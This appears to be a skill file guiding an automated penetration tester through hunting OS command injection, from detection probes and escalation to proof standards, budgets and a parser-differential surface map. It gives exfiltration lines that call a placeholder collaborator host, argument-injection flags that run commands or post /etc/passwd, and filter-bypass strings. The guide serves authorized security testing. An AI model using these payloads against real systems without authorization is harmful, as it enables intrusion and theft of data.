---
name: hunt-command-injection
description: OS command injection — shell metacharacters, blind/OOB detection, timing differentials, argument injection, filter bypass. Must demonstrate execution (output, callback, file, or measured timing), never a mere error.
---

# OS COMMAND INJECTION HUNTING

**Core:** User input reaches a shell, an exec call, or a command's
argument vector without a hard boundary. The class proves by
*execution*: output, a callback, a file, or a measured timing
differential. An error message is a candidate, not a finding.

## DETECT — where commands hide

```
Any feature that shells out: ping/traceroute/nslookup tools, file
conversion (ImageMagick, ffmpeg, pandoc), archive extraction, PDF
generation, git/svn operations, backup/export jobs, DNS lookups,
email piping, template rendering with system calls, "run diagnostics"
admin panels, webhook testers, CI triggers, filename handling in
upload pipelines (the filename is the argument nobody sanitises).
```

First probes per parameter (harmless, distinctive):

```bash
; id                    # separator append
| id                    # pipe
`id`  $(id)             # substitution
&& id  || id            # conditional
%0a id                  # newline
sleep test: ; sleep 5   # blind timing probe (see PROVE)
```

## INTERPRET — read the failure mode

```
Output in response        → in-band: extract `id`, then prove data
                            access (read a file the app can read)
No output, delay observed → blind/time-based: go to the timing proof
No output, no delay       → try OOB (DNS/HTTP callback) and argument
                            injection before concluding anything
Error mentioning a binary → the input reached an exec call; the shell
                            may be absent (execve with argv) — switch
                            to argument injection
500 on metachars only     → a filter or a parser is choking; map which
                            characters survive before escalating
```

## ESCALATE

**Blind / OOB.** Exfiltrate through a channel you control:
```bash
; nslookup $(whoami).YOURCOLLABORATOR        # DNS exfil
; curl http://YOURCOLLABORATOR/$(id|base64)  # HTTP exfil
```
Use the built-in `oob` tool as the callback listener
(`action=start` → embed `callback_url` + label → `action=poll`)
when the target can route back to this host. No reachable listener
→ the timing proof below is the fallback, not a shrug.

**Timing differentials.** Baseline first (median of 5 clean requests),
then `sleep 5` variants in each syntax the target's shell accepts.
Record both numbers; the proof is the delta, not the feeling.

**Argument injection.** When input becomes an argument to a known
binary, inject flags, not separators:
```
tar:    --checkpoint=1 --checkpoint-action=exec=id
curl:   -o /path/file  /  --config <url>
wget:   --post-file=/etc/passwd  -O-
git:    --upload-pack=touch${IFS}/tmp/pwn
ffmpeg: -i http://attacker/x  (SSRF-adjacent; file read via concat)
find:   -exec id \;
zip:    --unzip-command
```
Filenames beginning with `-` are arguments too: upload or create a
file named `--checkpoint-action=exec=id`-style and let the pipeline
process it.

**Filter bypass.** Map the filter before fighting it:
```
${IFS} instead of space      a${IFS}b, cat$IFS/etc/passwd
quote splicing               'i'd, "i"d, i\d
path tricks                  /etc/passwd → /etc/./passwd, //etc/passwd
env indirection              $HOME, ${PATH:0:1}
encoding                     %0a, %3b, double URL-encoding at the
                             layer that decodes twice
wildcard expansion           cat /etc/p*sswd, /bin/c?t
```

## PROVE

The class requires an **execution artifact** (findings-lifecycle §9):
command output in the response, a callback received, a file the
command created (read it back), or a **measured delay** — baseline
median and treatment median recorded, threshold stated in advance
(e.g. treatment ≥ baseline + 4s on a `sleep 5`).
- Negative control: run the same probe shape against a sibling
  parameter/endpoint that does not shell out; a "delay" there too
  means the timing proof is measuring the network, not the shell.
- A finding on a different parameter than the one under test is
  filed under its own evidence; the tested parameter's coverage row
  stays open until it is itself proven or closed.

## BUDGET

Per parameter: the separator set (≤ 6 probes) → one escalation
family at a time (timing ≤ 5 baseline + 5 treatment per syntax;
OOB ≤ 3 payloads; argument injection ≤ 8 flag probes). Stop a
parameter when execution is proven, or when every family has run
once with no differential — record which families ran. Never loop
payload wordlists against a parameter that showed no signal.

## SECOND-ORDER AND QUEUED EXECUTION

The parameter that stores the value is rarely the process that runs
it. Filenames, display names, webhook URLs, export titles, and
scheduled-report labels are executed later by workers, cron jobs,
thumbnailers, and admin tooling — often with more privilege and less
validation than the request path. For every stored field, ask which
downstream consumer treats it as a command, an argument, or a path,
and place the marker where that consumer will trip over it. Proof
then arrives on the consumer's schedule: poll the artifact (file,
callback, rendered output) on a stated interval, and record the
delay as part of the evidence. A negative read five seconds after
submission proves nothing about a nightly job.

## WINDOWS AND NON-SHELL INTERPRETERS

Not every sink is `/bin/sh`. Batch files parse `%VAR%` and caret
escapes, PowerShell has its own quoting and subexpression rules,
and many "exec" sinks are really a second interpreter in disguise:
a template engine with a system tag, a spreadsheet formula, a
log-format string, an image processor's delegate configuration.
Identify the interpreter before choosing separators — a probe set
built for POSIX shell reads as noise to all of these, and the
resulting negative is about the probe set, not the surface.

## PARSER / INTERPRETER-DIFFERENTIAL SURFACE MAP

Most injection classes are one shape: input written for one parser
is read by another, and the two disagree about where data ends and
instructions begin. Map the surface by interpreter, not by payload:

```
interpreter        where it hides                  differential to test
─────────────────  ──────────────────────────────  ─────────────────────
OS shell / argv    converters, diagnostics, git    separator vs argument
SQL / ORM builder  search, sort, filter params     quote vs operator;
                                                   sort keys are rarely
                                                   parameterised
NoSQL query        JSON bodies, operator objects   type juggling: string
                                                   vs {$ne:...} object
LDAP filter        directory search, login         * ( ) \ and NUL in
                                                   filter position
XPath / XQuery     XML search, config lookup       quote breakout in
                                                   predicate position
Expression lang.   SpEL/OGNL/MVEL/JEXL in rules,   #{...} / ${...}
                   notifications, workflow steps   evaluation vs literal
Template engine    email/PDF/report rendering      {{7*7}} evaluated, or
                                                   reflected verbatim
XML parser         SOAP, imports, docx/xlsx        entity expansion,
                                                   external resolution
CSV / spreadsheet  exports opened by staff         leading = + - @ cells
Log formatter      audit trails, admin viewers     newline forging, format
                                                   specifiers in values
Email headers      contact forms, invites          CRLF in subject/name
URL / redirect     next/return parameters          scheme and host parsing
                                                   disagreement
JSON merge         profile/settings updates        __proto__ key handling
```

For each row that exists on the target: (1) name the interpreter
and the exact field reaching it; (2) run the benign differential
first — an expression that evaluates to a known value, a wildcard
that widens a result set, a sort key that reorders — because a
differential you can predict is worth more than an error you
cannot; (3) escalate only along the row you are on, and file the
finding under the interpreter that actually executed, not the one
you first suspected. Rows with no surface are ruled out with the
product fact that removes them ("no XML parser accepts user
documents"), never silently skipped.

## COMMON FALSE POSITIVES

- A WAF or validator erroring on metacharacters proves a filter
  exists, not that a shell does.
- Timing that also appears on the control parameter is network or
  cache behaviour; the differential is the proof, not the delay.
- Output echoed from your own input (the payload reflected in an
  error page) is reflection, not execution — the marker must be a
  value only the command could produce.
